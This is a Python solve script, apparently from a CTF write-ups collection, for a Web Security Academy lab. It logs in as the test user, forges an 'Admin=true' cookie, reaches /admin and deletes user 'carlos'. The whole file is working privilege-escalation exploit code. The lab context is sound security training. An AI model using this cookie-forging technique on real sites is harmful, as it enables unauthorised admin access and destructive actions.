#!/usr/bin/env python3
"""Full scripted solve: log in to get a real session, forge Admin=true, delete carlos.

Why the explicit jar: Python's HTTPCookieProcessor will NOT add jar cookies if the request
already carries a Cookie header. So to send session (from login) AND a forged Admin cookie,
the forged one must go into the jar, not into a manual header.

Run:  python3 solve.py https://<lab-id>.web-security-academy.net
"""
import sys, re, http.cookiejar, urllib.request
from urllib.parse import urlsplit

sys.path.insert(0, "/Users/napatcholthaipanich/Dev/ctf-writeups/tools/webkit")
from web_probe import do  # noqa: E402  do(opener, method, url, headers, data)

LAB = (sys.argv[1] if len(sys.argv) > 1 else "").rstrip("/")
assert LAB.startswith("http"), "pass the lab URL, e.g. python3 solve.py https://ID.web-security-academy.net"
HOST = urlsplit(LAB).hostname

jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

# 1. GET /login -> scrape the CSRF token (session cookie lands in the jar automatically)
_, _, body = do(op, "GET", f"{LAB}/login", {}, None)
m = re.search(r'name="csrf"\s+value="([^"]+)"', body.decode("utf-8", "replace"))
assert m, "no CSRF token on /login — page changed?"
csrf = m.group(1)

# 2. POST /login -> authenticates the session held in the jar
do(op, "POST", f"{LAB}/login",
   {"Content-Type": "application/x-www-form-urlencoded"},
   f"csrf={csrf}&username=wiener&password=peter")

# 3. forge Admin=true BY ADDING IT TO THE JAR (rides alongside session on every request)
jar.set_cookie(http.cookiejar.Cookie(
    version=0, name="Admin", value="true", port=None, port_specified=False,
    domain=HOST, domain_specified=True, domain_initial_dot=False,
    path="/", path_specified=True, secure=False, expires=None, discard=True,
    comment=None, comment_url=None, rest={}, rfc2109=False))

# 4. open the panel, then delete carlos
code, _, panel = do(op, "GET", f"{LAB}/admin", {}, None)
print("GET /admin ->", code, ("(admin panel)" if b"delete" in panel.lower() else "(NOT admin!)"))
code, _, _ = do(op, "GET", f"{LAB}/admin/delete?username=carlos", {}, None)
print("GET /admin/delete?username=carlos ->", code)
print("done — check the lab is marked solved")
